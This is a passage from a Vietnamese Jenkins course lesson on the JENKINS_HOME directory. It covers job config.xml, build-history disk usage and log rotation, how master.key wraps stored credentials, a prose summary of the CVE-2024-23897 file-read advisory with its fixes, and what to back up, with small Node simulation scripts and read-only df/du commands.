<div class="lz-layer"><span class="lz-k">plugins/</span><span class="lz-v">Gói plugin (phần mở rộng) <code>.jpi</code>/<code>.hpi</code>, kèm các thư mục giải nén ra từ chúng.</span></div>
<div class="lz-layer"><span class="lz-k">nodes/ · users/</span><span class="lz-v">Cấu hình agent và tài khoản người dùng nội bộ.</span></div>
<div class="lz-layer"><span class="lz-k">workspace/ · war/ · cache/ · tools/</span><span class="lz-v">Đồ dựng lại được: mã checkout của build trên built-in node, bản giải nén của Jenkins, đồ tải về.</span></div>
</div>
<p><strong>Folder</strong> (thư mục gom job trên giao diện) lồng thư mục y như tên: job <code>labflow-deploy</code> trong folder <code>doi-web</code> nằm ở <code>jobs/doi-web/jobs/labflow-deploy/</code>. Workspace (thư mục làm việc) của build chạy trên agent thì nằm trên <em>agent</em>, không nằm ở đây.</p>

<h3>Chạy thử từng bước 1: dựng một JENKINS_HOME giả để tập</h3>
<p>Tạo thư mục <code>jgc-lab/b13</code>. Tệp <code>00-dung-nha.mjs</code> sinh một cây thư mục <em>giống bố cục</em> Jenkins để bạn tập mà không sợ làm hỏng. Nội dung bên trong là đồ giả, kích thước do bài tự đặt.</p>
<pre><code class="language-javascript">// Dựng một JENKINS_HOME GIẢ để tập đọc (KHÔNG phải do Jenkins sinh ra, mọi kích thước là tự đặt)
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const root = path.join(path.dirname(fileURLToPath(import.meta.url)), 'nha');
fs.rmSync(root, { recursive: true, force: true });

const put = (file, content) =&gt; {
  fs.mkdirSync(path.join(root, path.dirname(file)), { recursive: true });
  fs.writeFileSync(path.join(root, file), content);
};
const kib = (n) =&gt; Buffer.alloc(n * 1024, 'x');

put('config.xml', '&lt;hudson&gt;&lt;numExecutors&gt;0&lt;/numExecutors&gt;&lt;/hudson&gt;&#92;n');
put('credentials.xml', '&lt;!-- gia: noi cat credential cua kho System --&gt;&#92;n');
put('secrets/master.key', 'khoa-gia-khong-dung-that&#92;n');
put('secrets/hudson.util.Secret', 'khoa-gia-da-ma-hoa&#92;n');
put('nodes/agent1/config.xml', '&lt;slave&gt;&lt;name&gt;agent1&lt;/name&gt;&lt;/slave&gt;&#92;n');
put('users/admin_123/config.xml', '&lt;user/&gt;&#92;n');
put('plugins/git.jpi', kib(300));
put('plugins/git/WEB-INF/classes.bin', kib(600));
put('war/jenkins-giai-nen.bin', kib(900));
put('workspace/labflow-test/node_modules.bin', kib(1500));

// Job Pipeline đọc Jenkinsfile từ Git, giữ 10 build
const pipelineXml = &#96;&lt;?xml version='1.1' encoding='UTF-8'?&gt;
&lt;flow-definition plugin="workflow-job"&gt;
  &lt;description&gt;Test LabFlow&lt;/description&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;daysToKeep&gt;-1&lt;/daysToKeep&gt;
        &lt;numToKeep&gt;10&lt;/numToKeep&gt;
        &lt;artifactDaysToKeep&gt;-1&lt;/artifactDaysToKeep&gt;
        &lt;artifactNumToKeep&gt;3&lt;/artifactNumToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;definition class="org.jenkinsci.plugins.workflow.cps.CpsScmFlowDefinition" plugin="workflow-cps"&gt;
    &lt;scriptPath&gt;Jenkinsfile&lt;/scriptPath&gt;
  &lt;/definition&gt;
&lt;/flow-definition&gt;
&#96;;
// Job freestyle trong folder doi-web: lệnh nằm thẳng trong XML, không giới hạn lịch sử
const freestyleXml = &#96;&lt;?xml version='1.1' encoding='UTF-8'?&gt;
&lt;project&gt;
  &lt;description&gt;Deploy LabFlow (bam tay)&lt;/description&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;./deploy.sh staging&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
&lt;/project&gt;
&#96;;

function job(dir, xml, builds, logKib, artifactKib) {
  put(&#96;&#36;{dir}/config.xml&#96;, xml);
  put(&#96;&#36;{dir}/nextBuildNumber&#96;, &#96;&#36;{builds + 1}&#92;n&#96;);
  for (let n = 1; n &lt;= builds; n++) {
    put(&#96;&#36;{dir}/builds/&#36;{n}/build.xml&#96;, '&lt;flow-build&gt;&lt;result&gt;SUCCESS&lt;/result&gt;&lt;/flow-build&gt;&#92;n');
    put(&#96;&#36;{dir}/builds/&#36;{n}/log&#96;, kib(logKib));
    if (artifactKib) put(&#96;&#36;{dir}/builds/&#36;{n}/archive/labflow.tgz&#96;, kib(artifactKib));
  }
}
job('jobs/labflow-test', pipelineXml, 10, 20, 0);
put('jobs/doi-web/config.xml', '&lt;com.cloudbees.hudson.plugins.folder.Folder/&gt;&#92;n');
job('jobs/doi-web/jobs/labflow-deploy', freestyleXml, 40, 40, 200);

console.log('đã dựng JENKINS_HOME giả ở thư mục nha/');</code></pre>
<p>Chạy <code>node 00-dung-nha.mjs</code> (máy soạn: macOS arm64, Node 26.8.1; chỉ cần Node 22 và không cần gói nào):</p>
<div class="out">đã dựng JENKINS_HOME giả ở thư mục nha/</div>

<h3>config.xml của job: thứ bạn bấm trên web nằm ở đây</h3>
<p>Mỗi lần bạn bấm Save ở trang cấu hình job, Jenkins ghi lại <code>jobs/&lt;tên&gt;/config.xml</code>. Đây là một bản rút gọn của job Pipeline (tệp thật có thêm nhiều thẻ và ghi phiên bản plugin):</p>
<pre><code class="language-text">&lt;?xml version='1.1' encoding='UTF-8'?&gt;
&lt;flow-definition plugin="workflow-job"&gt;
  &lt;description&gt;Test LabFlow&lt;/description&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;daysToKeep&gt;-1&lt;/daysToKeep&gt;
        &lt;numToKeep&gt;10&lt;/numToKeep&gt;
        &lt;artifactDaysToKeep&gt;-1&lt;/artifactDaysToKeep&gt;
        &lt;artifactNumToKeep&gt;3&lt;/artifactNumToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;definition class="org.jenkinsci.plugins.workflow.cps.CpsScmFlowDefinition" plugin="workflow-cps"&gt;
    &lt;scriptPath&gt;Jenkinsfile&lt;/scriptPath&gt;
  &lt;/definition&gt;
&lt;/flow-definition&gt;</code></pre>
<p>Đọc ba chỗ. Thẻ ngoài cùng cho biết loại job: <code>flow-definition</code> là Pipeline, <code>project</code> là Freestyle (job bấm tay trên giao diện). <code>scriptPath</code> cho biết Pipeline đọc <code>Jenkinsfile</code> từ Git. <code>LogRotator</code> (bộ xoay vòng log) là luật giữ bao nhiêu build.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Bấm Save trên web</span><span class="lz-d">Jenkins đổi cấu hình đang giữ trong bộ nhớ.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Ghi config.xml</span><span class="lz-d">Tệp trên đĩa được viết lại. Git không hề biết.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Build chạy</span><span class="lz-d">Tạo builds/số/ để ghi log và kết quả.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Controller khởi động lại</span><span class="lz-d">Jenkins đọc lại các tệp XML để dựng lại mọi thứ.</span></div>
</div>
<p>Hệ quả của sơ đồ: nếu bạn sửa tay <code>config.xml</code> trên đĩa, Jenkins đang chạy <em>chưa biết</em>. Nó chỉ đọc lại khi khởi động lại, hoặc khi người quản trị bấm <strong>Manage Jenkins → Reload Configuration from Disk</strong> (nạp lại cấu hình từ đĩa). Ai đó bấm Save trên web trước lúc đó thì phần sửa tay bị ghi đè.</p>

<h3>Chạy thử từng bước 2: đọc nhanh mọi job</h3>
<p>Nhận một Jenkins lạ, câu hỏi đầu tiên là "job nào có Jenkinsfile trong Git, job nào chỉ sống trong XML". Lưu thành <code>02-doc-job.mjs</code>:</p>
<pre><code class="language-javascript">// Mỗi job có một config.xml: đọc nhanh loại job, lệnh nằm ở đâu, có giới hạn lịch sử không
import fs from 'node:fs';
import path from 'node:path';

const root = process.argv[2];
if (!root) throw new Error('cách dùng: node 02-doc-job.mjs &lt;thư mục JENKINS_HOME&gt;');

const tag = (xml, name) =&gt; xml.match(new RegExp(&#96;&lt;&#36;{name}&gt;([^&lt;]*)&lt;/&#36;{name}&gt;&#96;))?.[1];
const kinds = { 'flow-definition': 'Pipeline', project: 'Freestyle', 'com.cloudbees.hudson.plugins.folder.Folder': 'Folder' };

function walk(dir, prefix) {
  if (!fs.existsSync(dir)) return;
  for (const name of fs.readdirSync(dir).sort()) {
    const xml = fs.readFileSync(path.join(dir, name, 'config.xml'), 'utf8');
    const rootTag = xml.replace(/&lt;&#92;?xml[^&gt;]*&#92;?&gt;/, '').match(/&lt;([A-Za-z][&#92;w.-]*)/)[1];
    const kind = kinds[rootTag] ?? rootTag;
    const full = prefix + name;
    if (kind === 'Folder') {
      console.log(&#96;&#36;{full}  [Folder]&#96;);
      walk(path.join(dir, name, 'jobs'), &#96;&#36;{full}/&#96;);
      continue;
    }
    const where = tag(xml, 'scriptPath') ? &#96;Git: &#36;{tag(xml, 'scriptPath')}&#96;
      : tag(xml, 'command') ? &#96;trong XML: &#36;{tag(xml, 'command').split('&#92;n')[0]}&#96;
      : tag(xml, 'script') ? 'trong XML: Pipeline script dán tay' : 'không rõ';
    // LogRotator ghi -1 khi không giới hạn theo tiêu chí đó
    const limit = (name) =&gt; { const v = tag(xml, name); return v === '-1' ? undefined : v; };
    const num = limit('numToKeep');
    const days = limit('daysToKeep');
    const keep = [num &amp;&amp; &#96;&#36;{num} build&#96;, days &amp;&amp; &#96;&#36;{days} ngày&#96;].filter(Boolean).join(', ');
    console.log(&#96;&#36;{full}  [&#36;{kind}]&#96;);
    console.log(&#96;    việc làm nằm ở  &#36;{where}&#96;);
    console.log(&#96;    giữ lịch sử     &#36;{keep || 'KHÔNG GIỚI HẠN số build, số ngày trong config.xml của job'}&#96;);
  }
}
walk(path.join(root, 'jobs'), '');</code></pre>
<p>Chạy <code>node 02-doc-job.mjs nha</code>:</p>
<div class="out">doi-web  [Folder]
doi-web/labflow-deploy  [Freestyle]
    việc làm nằm ở  trong XML: ./deploy.sh staging
    giữ lịch sử     KHÔNG GIỚI HẠN số build, số ngày trong config.xml của job
labflow-test  [Pipeline]
    việc làm nằm ở  Git: Jenkinsfile
    giữ lịch sử     10 build</div>
<p>Trong <code>config.xml</code>, <code>-1</code> nghĩa là "không giới hạn theo tiêu chí này". Job chỉ giới hạn theo ngày, hoặc chỉ giới hạn artifact, vẫn có <code>&lt;numToKeep&gt;-1&lt;/numToKeep&gt;</code>. Vì vậy script bỏ qua giá trị <code>-1</code> và in thêm số ngày nếu <code>daysToKeep</code> có đặt, ví dụ <code>30 ngày</code>. Dòng "giữ lịch sử" chỉ nói về số build và số ngày, không nói về giới hạn artifact.</p>
<p>Dòng đáng lo là <code>doi-web/labflow-deploy</code>: lệnh deploy chỉ nằm trong XML trên controller, không ai review (soát lại) được, và lịch sử không có giới hạn trong cấu hình của job. Chuyện đưa job đó vào Git học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">bài 1.4</a>. (Script này đọc XML bằng cách tìm chữ, đủ để khảo sát nhanh, không thay được trình đọc XML thật; nó cũng không đi vào các job nhánh của Multibranch (loại job tự tạo theo từng nhánh Git).)</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "job nào cũng có Jenkinsfile trong Git rồi, mất Jenkins thì dựng lại được".</strong> Jenkinsfile chỉ mô tả các bước. Đường dẫn repo, trigger (tín hiệu kích hoạt build) đặt trên giao diện, credential, quyền, cấu hình plugin và số thứ tự build vẫn nằm trong JENKINS_HOME. Cách tránh: liệt kê thử "nếu volume này biến mất, tôi gõ lại được những gì từ Git" và coi phần còn lại là thứ phải sao lưu.</p></div>

<h3>Lịch sử build chiếm đĩa</h3>
<p>Mỗi build thêm một thư mục <code>builds/&lt;số&gt;/</code>: <code>log</code> (chữ của Console Output), <code>build.xml</code> (kết quả, thời gian) và có thể có <code>archive/</code>, nơi chứa <strong>artifact</strong> (tệp kết quả được giữ lại, ví dụ gói đã build). Một job không đặt giới hạn thì thư mục này cứ lớn dần.</p>
<p><strong>Đo ngay trên controller thật.</strong> Máy chạy Jenkins thường không có Node, nhưng Linux có sẵn <code>df</code> và <code>du</code>. Các lệnh dưới chỉ đọc, không sửa hay xoá gì:</p>
<pre><code class="language-bash">JENKINS_HOME=/var/lib/jenkins   <span class="tok-comment"># thay bằng đường dẫn ở mục Home directory</span>
df -h "$JENKINS_HOME"                       <span class="tok-comment"># ổ chứa nó còn bao nhiêu chỗ</span>
du -sh "$JENKINS_HOME"/* | sort -h          <span class="tok-comment"># ngăn nào lớn nhất (nằm cuối)</span>
du -sh "$JENKINS_HOME"/jobs/* | sort -h     <span class="tok-comment"># job hoặc folder nào lớn nhất</span></code></pre>
<p>Job trong folder nằm <em>lồng bên trong</em>, nên ở lệnh cuối cả folder <code>doi-web</code> chỉ hiện một dòng. Đi tiếp xuống một tầng bằng <code>du -sh "$JENKINS_HOME"/jobs/doi-web/jobs/* | sort -h</code>. Nếu gặp <code>Permission denied</code> thì tổng đang thiếu: xin người quản máy chạy hộ bằng tài khoản đủ quyền. Thư mục rất lớn thì <code>du</code> chạy lâu và làm đĩa bận thêm.</p>
<div class="callout warn"><p><strong>Xem đĩa nào đầy trước.</strong> Lỗi "hết chỗ trên đĩa" trong một build có thể là đĩa của <em>agent</em>, nơi chứa workspace, chứ không phải của controller. Console Output ghi build chạy trên node nào ở dòng <code>Running on …</code>. Khi đó chạy <code>df -h</code> trên chính agent ấy, tại thư mục làm việc của nó (Remote root directory trong cấu hình node).</p></div>
<p>Muốn tách thêm theo <em>loại</em> dữ liệu (log, artifact, plugin), trên máy tập có Node bạn lưu thành <code>01-soi-dia.mjs</code>. Nó chỉ đọc <em>kích thước</em>, không mở nội dung tệp nào:</p>
<pre><code class="language-javascript">// Đĩa của một JENKINS_HOME đang đi đâu? Chỉ ĐỌC kích thước, không mở nội dung tệp.
import fs from 'node:fs';
import path from 'node:path';

const root = process.argv[2];
if (!root) throw new Error('cách dùng: node 01-soi-dia.mjs &lt;thư mục JENKINS_HOME&gt;');

const groupOf = (p) =&gt; {
  if (/^(war|cache|tools)&#92;//.test(p)) return 'tải lại được (war, cache, tools)';
  if (/^workspace&#92;//.test(p)) return 'workspace';
  if (/^plugins&#92;/[^/]+&#92;//.test(p)) return 'plugin đã giải nén';
  if (/^plugins&#92;//.test(p)) return 'gói plugin (.jpi/.hpi)';
  if (/^secrets&#92;//.test(p)) return 'secrets/';
  if (/&#92;/builds&#92;/&#92;d+&#92;/archive&#92;//.test(p)) return 'artifact đã lưu';
  if (/&#92;/builds&#92;//.test(p)) return 'lịch sử build (log, build.xml)';
  return 'cấu hình';
};

const groups = new Map();
const jobs = new Map();
for (const entry of fs.readdirSync(root, { recursive: true, withFileTypes: true })) {
  if (!entry.isFile()) continue;
  const full = path.join(entry.parentPath, entry.name);
  const rel = path.relative(root, full).split(path.sep).join('/');
  const size = fs.statSync(full).size;
  groups.set(groupOf(rel), (groups.get(groupOf(rel)) ?? 0) + size);
  const m = rel.match(/^jobs&#92;/(.+?)&#92;/builds&#92;/(&#92;d+)&#92;//);
  if (m) {
    const name = m[1].replaceAll('/jobs/', '/'); // folder lồng nhau: jobs/A/jobs/B
    const j = jobs.get(name) ?? { size: 0, builds: new Set() };
    j.size += size;
    j.builds.add(m[2]);
    jobs.set(name, j);
  }
}

const mib = (b) =&gt; (b / 1024 / 1024).toFixed(2).padStart(7) + ' MiB';
console.log('== theo loại ==');
for (const [g, s] of [...groups].sort((a, b) =&gt; b[1] - a[1])) console.log(mib(s), ' ', g);
console.log('== theo job (chỉ phần builds/) ==');
for (const [n, j] of [...jobs].sort((a, b) =&gt; b[1].size - a[1].size)) console.log(mib(j.size), &#96; &#36;{j.builds.size} build  &#36;{n}&#96;);</code></pre>
<p>Chạy <code>node 01-soi-dia.mjs nha</code> (số đo là của thư mục giả):</p>
<div class="out">== theo loại ==
   7.81 MiB   artifact đã lưu
   1.76 MiB   lịch sử build (log, build.xml)
   1.46 MiB   workspace
   0.88 MiB   tải lại được (war, cache, tools)
   0.59 MiB   plugin đã giải nén
   0.29 MiB   gói plugin (.jpi/.hpi)
   0.00 MiB   cấu hình
   0.00 MiB   secrets/
== theo job (chỉ phần builds/) ==
   9.38 MiB  40 build  doi-web/labflow-deploy
   0.20 MiB  10 build  labflow-test</div>
<p>Đọc từ trên xuống: artifact đứng đầu, và gần như toàn bộ phần <code>builds/</code> thuộc về một job. Đó là kiểu câu trả lời người hướng dẫn cần: <em>job nào, loại dữ liệu nào</em>, chứ không phải "đĩa đầy".</p>

<h3>Giới hạn lịch sử: buildDiscarder giữ gì, xoá gì</h3>
<p>Trong Jenkinsfile declarative, luật giữ lịch sử viết ở <code>options</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    buildDiscarder(logRotator(numToKeepStr: '50', artifactNumToKeepStr: '5'))
  }
  stages {
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
  }
}</code></pre>
<p>(Đoạn này không chạy trong bài — cần Jenkins; luật giữ/xoá tương đương được mô phỏng ngay dưới.) <code>numToKeepStr</code> là số build được giữ log; <code>artifactNumToKeepStr</code> là số build còn giữ artifact. Còn có <code>daysToKeepStr</code> và <code>artifactDaysToKeepStr</code> để giới hạn theo số ngày. Vì luật nằm trong Jenkinsfile, Jenkins chỉ biết nó sau khi pipeline đã đọc tệp ấy trong một lần chạy. Cú pháp đầy đủ của <code>options</code> sẽ học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">bài 2.2</a>.</p>
<p>Có những build luật <em>không</em> xoá: build được bấm "Keep this build forever" (giữ mãi), lần thành công gần nhất, lần ổn định gần nhất, và build đang chạy. "Thành công" ở đây gồm cả <code>UNSTABLE</code> (chạy xong nhưng có test hỏng); "ổn định" chỉ là <code>SUCCESS</code>. Lưu thành <code>03-giu-build.mjs</code>:</p>
<pre><code class="language-javascript">// logRotator giữ build nào, xoá build nào?
console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo mã nguồn hudson/tasks/LogRotator.java (jenkinsci/jenkins, nhánh master)');

// build mới nhất đứng đầu; #1 được người dùng bấm "Keep this build forever"
const results = ['FAILURE', 'FAILURE', 'UNSTABLE', 'FAILURE', 'SUCCESS', 'FAILURE', 'SUCCESS', 'SUCCESS'];
const builds = results.map((result, i) =&gt; ({ n: results.length - i, result, keepForever: results.length - i === 1 }));

function rotate(list, { numToKeep, artifactNumToKeep }) {
  const lastSuccessful = list.find((b) =&gt; b.result === 'SUCCESS' || b.result === 'UNSTABLE');
  const lastStable = list.find((b) =&gt; b.result === 'SUCCESS');
  const protectedBy = (b) =&gt; (b.keepForever ? 'giữ mãi' : b === lastSuccessful ? 'lần thành công cuối'
    : b === lastStable ? 'lần ổn định cuối' : null);
  return list.map((b, i) =&gt; {
    const why = protectedBy(b);
    let action = 'giữ log + artifact';
    if (!why &amp;&amp; i &gt;= numToKeep) action = 'XOÁ cả build';
    else if (!why &amp;&amp; i &gt;= artifactNumToKeep) action = 'giữ log, xoá artifact';
    return &#96;#&#36;{b.n}  &#36;{b.result.padEnd(8)} &#36;{action}&#36;{why ? &#96;   (được bảo vệ: &#36;{why})&#96; : ''}&#96;;
  });
}

console.log('numToKeep=3, artifactNumToKeep=1');
console.log(rotate(builds, { numToKeep: 3, artifactNumToKeep: 1 }).join('&#92;n'));

// Ước lượng đĩa cho một job — mọi con số đầu vào là GIẢ ĐỊNH
const perDay = 20, days = 30, logMiB = 1, artifactMiB = 80;
const total = perDay * days * (logMiB + artifactMiB);
const limited = 50 * logMiB + 5 * artifactMiB;
console.log(&#96;&#92;nGIẢ ĐỊNH: &#36;{perDay} build/ngày, &#36;{days} ngày, log &#36;{logMiB} MiB, artifact &#36;{artifactMiB} MiB&#96;);
console.log(&#96;không giới hạn:                    &#36;{(total / 1024).toFixed(1)} GiB&#96;);
console.log(&#96;numToKeep=50, artifactNumToKeep=5: &#36;{limited} MiB (chưa tính build được bảo vệ)&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo mã nguồn hudson/tasks/LogRotator.java (jenkinsci/jenkins, nhánh master)
numToKeep=3, artifactNumToKeep=1
#8  FAILURE  giữ log + artifact
#7  FAILURE  giữ log, xoá artifact
#6  UNSTABLE giữ log + artifact   (được bảo vệ: lần thành công cuối)
#5  FAILURE  XOÁ cả build
#4  SUCCESS  giữ log + artifact   (được bảo vệ: lần ổn định cuối)
#3  FAILURE  XOÁ cả build
#2  SUCCESS  XOÁ cả build
#1  SUCCESS  giữ log + artifact   (được bảo vệ: giữ mãi)

GIẢ ĐỊNH: 20 build/ngày, 30 ngày, log 1 MiB, artifact 80 MiB
không giới hạn:                    47.5 GiB
numToKeep=50, artifactNumToKeep=5: 450 MiB (chưa tính build được bảo vệ)</div>
<p>Nhìn <code>#4</code> và <code>#1</code>: chúng cũ hơn giới hạn 3 build nhưng vẫn còn. Vì vậy đặt "giữ 3" mà thấy 5 thư mục là bình thường. Phần dưới là phép tính nháp: thay bốn con số giả định bằng số của dự án bạn rồi tính lại. Artifact thường là phần nên cắt mạnh trước, vì log còn dùng để điều tra.</p>
<div class="callout warn"><p><strong>Đừng xoá bằng <code>rm -rf</code> khi Jenkins đang chạy.</strong> Jenkins còn giữ danh sách build trong bộ nhớ và có thể đang ghi vào đó. Xoá qua giao diện (Delete build) hoặc đặt luật rồi để Jenkins xoá. Nếu đĩa đã đầy tới mức giao diện không chạy được, báo người quản Jenkins trước khi đụng vào tệp.</p></div>
<p>cuongthai.com đã gặp đúng loại sự cố này ở chỗ khác: ngày 18/08/2026 một lần deploy chết giữa chừng vì <code>no space left on device</code> (hết chỗ trên đĩa), và trước đó cache build từng phình trên chính đĩa chứa PostgreSQL. Đồ dựng lại được mà không ai đặt trần thì sớm muộn chiếm chỗ của đồ không dựng lại được.</p>

<h3>secrets/ và credentials.xml: khoá bọc khoá</h3>
<p>Khi bạn lưu mật khẩu trong Jenkins, tệp XML không ghi chữ gốc mà ghi một chuỗi đã <strong>mã hoá</strong> (biến thành chữ không đọc được nếu thiếu khoá), thường thấy dạng <code>{…}</code>. Jenkins dùng AES (một chuẩn mã hoá đối xứng: cùng một khoá để khoá và mở). Credential của kho dùng chung nằm trong <code>credentials.xml</code>; credential gắn vào một folder nằm trong cấu hình của folder đó.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">secrets/master.key</span><span class="lz-t">Chìa gốc</span><span class="lz-d">Nằm trên đĩa ở dạng KHÔNG mã hoá. Nó mở lớp khoá bên dưới.</span></div>
<div class="lz-step"><span class="lz-k">secrets/hudson.util.Secret</span><span class="lz-t">Khoá dữ liệu</span><span class="lz-d">Được master.key mã hoá. Dùng để mã hoá các bí mật.</span></div>
<div class="lz-step"><span class="lz-k">credentials.xml</span><span class="lz-t">Bí mật đã mã hoá</span><span class="lz-d">Chuỗi {…} trong XML.</span></div>
<div class="lz-step"><span class="lz-k">lúc build chạy</span><span class="lz-t">Chữ gốc</span><span class="lz-d">Jenkins giải mã rồi đưa vào bước cần dùng.</span></div>
</div>
<p>Liên tưởng: két sắt chứa chìa của các ngăn tủ, còn chìa két treo ngay trong phòng. Mã hoá này chống được việc <em>vô tình lộ một tệp XML</em>. Nó không chống được người đọc được cả thư mục. Tài liệu bảo mật của Jenkins nói thẳng: <code>master.key</code> không bảo vệ được trước kẻ truy cập trực tiếp vào tệp đó, và thư mục <code>secrets/</code> chỉ nên cho tài khoản chạy Jenkins đọc, ghi (↪ <a href="/courses/linux-bash/learn?lessonSlug=lnx-4-1-mo-hinh-quyen">quyền tệp trên Linux</a>). Một số loại credential (như tệp bí mật) còn dùng thêm khoá khác trong cùng thư mục, nên sao lưu thì chép cả thư mục, đừng chọn lẻ.</p>
<p>Thử ý tưởng đó bằng mô phỏng. Lưu thành <code>04-ba-lop-khoa.mjs</code>:</p>
<pre><code class="language-javascript">// Vì sao mất master.key là mất bí mật, còn lấy được CẢ BA tệp là đọc được hết
import crypto from 'node:crypto';

console.log('MÔ PHỎNG (không phải định dạng thật của Jenkins) — ý "khoá bọc khoá" theo jenkins.io/doc/developer/security/secrets');

const seal = (key, data) =&gt; {
  const iv = crypto.randomBytes(16);
  const c = crypto.createCipheriv('aes-128-cbc', key, iv);
  return Buffer.concat([iv, c.update(data), c.final()]);
};
const open = (key, box) =&gt; {
  const d = crypto.createDecipheriv('aes-128-cbc', key, box.subarray(0, 16));
  return Buffer.concat([d.update(box.subarray(16)), d.final()]);
};
const toKey = (text) =&gt; crypto.createHash('sha256').update(text).digest().subarray(0, 16);

// lớp 1: master.key (chữ thường, không mã hoá)  lớp 2: khoá dữ liệu  lớp 3: bí mật
const masterKeyFile = crypto.randomBytes(32).toString('hex');
const dataKey = crypto.randomBytes(16);
const secretKeyFile = seal(toKey(masterKeyFile), dataKey);
const password = 'mat-khau-gia-' + crypto.randomBytes(3).toString('hex');
const credentialValue = '{' + seal(dataKey, Buffer.from(password)).toString('base64') + '}';

console.log('trong credentials.xml thấy:', credentialValue);

function restore(label, master) {
  try {
    const key = open(toKey(master), secretKeyFile);
    const plain = open(key, Buffer.from(credentialValue.slice(1, -1), 'base64'));
    console.log(label, '-&gt;', plain.toString() === password ? 'đọc lại được: ' + plain.toString() : 'ra rác');
  } catch {
    console.log(label, '-&gt; KHÔNG giải mã được');
  }
}
restore('có đủ master.key + khoá dữ liệu + credentials.xml', masterKeyFile);
restore('thiếu master.key (Jenkins mới tự sinh khoá khác)  ', crypto.randomBytes(32).toString('hex'));</code></pre>
<div class="out">MÔ PHỎNG (không phải định dạng thật của Jenkins) — ý "khoá bọc khoá" theo jenkins.io/doc/developer/security/secrets
trong credentials.xml thấy: {H493rI3s4gCApk9Udbxgxi+aXOt2RbwyxM57+dgW2pOSmVzJhY4s5a+vjaGZSlcx}
có đủ master.key + khoá dữ liệu + credentials.xml -&gt; đọc lại được: mat-khau-gia-8befd5
thiếu master.key (Jenkins mới tự sinh khoá khác)   -&gt; KHÔNG giải mã được</div>
<p>Hai dòng cuối là hai nửa của cùng một sự thật. <strong>Với đội vận hành:</strong> phục hồi mà thiếu <code>master.key</code> thì job còn nhưng bí mật không đọc được, phải nhập lại từng cái. <strong>Với kẻ xấu:</strong> có đủ bộ thì không cần phá mã gì cả. Chuỗi in ra mỗi lần chạy một khác vì khoá và IV (giá trị ngẫu nhiên đầu vào của phép mã hoá) sinh ngẫu nhiên.</p>

<h3>Góc kẻ xấu: đọc được tệp trên controller là đủ nguy</h3>
<p>Sự cố có thật: <strong>CVE-2024-23897</strong> (CVE là mã định danh lỗ hổng công khai), Jenkins công bố ngày 24/01/2024, mức Critical. CLI (giao diện dòng lệnh) tích hợp của Jenkins thay đối số dạng <code>@đường-dẫn</code> bằng nội dung tệp, nên cho phép đọc tệp tuỳ ý trên controller. Theo thông báo: người có quyền Overall/Read đọc được cả tệp; người không có quyền đó đọc được vài dòng đầu; cả tệp nhị phân chứa khoá mật mã cũng đọc được, kèm một số hạn chế. Thông báo nêu nhiều đường dẫn từ đó tới thực thi mã từ xa. Bản sửa: Jenkins 2.442, LTS 2.426.3 hoặc 2.440.1; cách chặn tạm là tắt truy cập CLI.</p>
<ul>
<li><strong>Vá theo advisory</strong> (thông báo bảo mật). Controller là nơi gom mọi chìa của công ty.</li>
<li><strong>Build không chạy trên controller</strong> (bài 1.2): một dòng <code>sh</code> ở đó đọc được những gì Jenkins đọc được.</li>
<li><strong>Quyền Administer rất lớn.</strong> Script Console (ô chạy mã Groovy ngay trên controller) chỉ người có quyền này dùng được, và tài liệu nói nó giải mã được credential đã cấu hình. Chi tiết rò rỉ ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">bài 4.3</a>.</li>
<li><strong>Bản sao lưu cũng là két.</strong> Tài liệu cảnh báo bản sao lưu vẫn có thể bị lợi dụng để lộ bí mật, kể cả khi đã loại <code>secrets/</code>. Hãy giới hạn người đọc và mã hoá nơi chứa.</li>
</ul>
<p><strong>Nếu</strong> bạn nghi controller đã bị đọc trộm? Vá xong chưa đủ. Phải coi mọi bí mật từng nằm ở đó là đã lộ và đổi tại nơi cấp (↪ <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">cách xử lý khi secret rò</a>).</p>

<h3>Sao lưu cái gì, bỏ cái gì</h3>
<table>
<thead><tr><th>Phần</th><th>Sao lưu?</th><th>Vì sao</th></tr></thead>
<tbody>
<tr><td><code>*.xml</code> ở gốc, <code>jobs/**/config.xml</code>, <code>nodes/</code>, <code>users/</code></td><td><strong>Có</strong></td><td>Cấu hình, nhỏ mà tốn công gõ lại nhất</td></tr>
<tr><td><code>secrets/</code> trừ <code>master.key</code></td><td><strong>Có</strong></td><td>Thiếu thì không giải mã được credential</td></tr>
<tr><td><code>secrets/master.key</code></td><td><strong>Có, cất RIÊNG</strong></td><td>Tài liệu dặn không để chung bản sao lưu</td></tr>
<tr><td><code>plugins/*.jpi</code>, <code>*.hpi</code></td><td>Có</td><td>Giữ đúng phiên bản đang chạy</td></tr>
<tr><td><code>jobs/**/builds/</code></td><td>Tuỳ đội</td><td>Cần lịch sử thì giữ</td></tr>
<tr><td><code>builds/*/archive/</code></td><td>Khi artifact phải giữ lâu</td><td>Có thể rất lớn</td></tr>
